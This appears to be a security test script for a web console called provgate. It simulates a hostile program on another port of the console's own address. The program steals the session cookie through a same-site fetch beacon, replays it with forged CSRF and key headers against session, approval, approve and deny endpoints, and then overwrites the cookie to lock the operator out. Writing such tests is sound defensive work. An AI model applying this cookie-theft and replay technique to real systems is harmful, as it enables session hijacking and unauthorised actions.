// A program on another port of the console's own address takes the cookie, uses it from
// outside the browser and overwrites it. Only --plain-address shares an address like this.
const { html, listen, receive, run, send, settled } = require("./browser.cjs");

run(async ({ base, login, cookie }, browser) => {
  const cookies = [];
  let extra = {};
  const evil = await listen((request, response) => {
    if (request.headers.cookie) cookies.push(request.headers.cookie);
    // The navigation from another site carries no Strict cookie. This request does:
    // it goes from the evil page to its own origin, which is the console's site.
    const beacon = '<script>fetch("/beacon").then(() => (document.title = "sent"))</script>';
    html(response, beacon, extra);
  });
  const evilPage = `http://127.0.0.1:${evil.address().port}/`;
  // A page of another site sends the browser on to the evil port.
  const start = await listen((_, response) =>
    html(response, `<script>location="${evilPage}"</script>`),
  );

  const context = await browser.newContext();
  const operatorPage = await context.newPage();
  await operatorPage.goto(base + login);
  const operator = await settled(operatorPage);

  const other = await context.newPage();
  await other.goto(`http://localhost:${start.address().port}/`);
  await other.waitForURL(evilPage);
  await other.waitForFunction(() => document.title === "sent");
  const stolen = cookies[0] ?? "";

  // The evil program uses the cookie itself and claims any header it likes.
  const headers = { cookie: stolen, origin: base, "x-provgate-csrf": "x", "x-provgate-key": "x" };
  const replay = {};
  const status = async (method, path) => (await fetch(base + path, { method, headers })).status;
  replay.session = await status("GET", "/api/session");
  replay.events = await status("GET", "/api/events");
  replay.approvals = await status("GET", "/api/approvals");
  replay.approve = await status("POST", "/api/approvals/a1/approve");
  replay.deny = await status("POST", "/api/approvals/a1/deny");
  delete headers["x-provgate-key"];
  replay.keyless = await status("GET", "/api/session");

  extra = { "set-cookie": `${cookie}=junk; Path=/` };
  await other.goto(evilPage);
  await operatorPage.reload();
  const lockedOut = (await settled(operatorPage)).title;
  send("locked out");

  await operatorPage.goto(base + (await receive()));
  const afterNewLink = await settled(operatorPage);
  const secondPage = await context.newPage(); // a tab without the fragment finds the stored key
  await secondPage.goto(base + "/");
  send({
    operator,
    stolen: stolen.includes(cookie + "="),
    replay,
    locked_out: lockedOut,
    after_new_link: afterNewLink,
    second_page: (await settled(secondPage)).title,
  });
});
